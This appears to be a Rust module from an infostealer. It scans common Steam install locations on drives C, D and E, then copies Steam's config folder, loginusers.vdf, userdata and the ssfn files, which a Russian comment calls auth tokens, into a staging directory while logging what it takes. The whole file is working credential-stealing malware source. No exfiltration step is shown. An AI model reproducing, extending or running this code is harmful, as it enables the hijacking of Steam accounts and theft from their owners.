use std::fs;
use std::path::{Path, PathBuf};
use md5::{Md5, Digest};

pub fn collect(base: &PathBuf) -> String {
    let mut out = String::new();
    let mut steam_dirs: Vec<PathBuf> = vec![];

    // стандартные пути
    if let Some(p) = dirs::data_dir() { steam_dirs.push(p.join("Steam")); }
    if let Some(p) = dirs::data_local_dir() { steam_dirs.push(p.join("Steam")); }
    // Program Files
    for drive in ["C:", "D:", "E:"] {
        steam_dirs.push(PathBuf::from(format!("{}\\Program Files (x86)\\Steam", drive)));
        steam_dirs.push(PathBuf::from(format!("{}\\Program Files\\Steam", drive)));
        steam_dirs.push(PathBuf::from(format!("{}\\Steam", drive)));
    }

    for root in steam_dirs {
        if !root.exists() { continue; }
        // config
        let cfg = root.join("config");
        if cfg.exists() {
            let dest = base.join(format!("steam_config_{}", unique_suffix(&cfg)));
            if copy_dir_recursive(&cfg, &dest).is_ok() {
                out.push_str(&format!("\n[steam] config -> {}", dest.display()));
            }
        }
        // ssfn / loginusers.vdf / userdata
        let loginusers = root.join("config").join("loginusers.vdf");
        if loginusers.exists() {
            let _ = fs::copy(&loginusers, base.join("steam_loginusers.vdf"));
        }
        let userdata = root.join("userdata");
        if userdata.exists() {
            let dest = base.join(format!("steam_userdata_{}", unique_suffix(&userdata)));
            if copy_dir_recursive(&userdata, &dest).is_ok() {
                out.push_str(&format!("\n[steam] userdata -> {}", dest.display()));
            }
        }
        // ssfn* файлы (auth tokens)
        if let Ok(rd) = fs::read_dir(&root) {
            for e in rd.flatten() {
                let n = e.file_name().to_string_lossy().to_string();
                if n.starts_with("ssfn") {
                    let _ = fs::copy(e.path(), base.join(&n));
                    out.push_str(&format!("\n[steam] {}", n));
                }
            }
        }
    }
    out
}

fn unique_suffix(p: &Path) -> String {
    let mut h = Md5::new();
    h.update(p.to_string_lossy().as_bytes());
    format!("{:x}", h.finalize())[..8].to_string()
}

fn copy_dir_recursive(src: &Path, dst: &Path) -> std::io::Result<()> {
    fs::create_dir_all(dst)?;
    for e in fs::read_dir(src)?.flatten() {
        let p = e.path();
        let name = p.file_name().unwrap();
        let d = dst.join(name);
        if p.is_dir() { copy_dir_recursive(&p, &d)?; }
        else { fs::copy(&p, &d)?; }
    }
    Ok(())
}
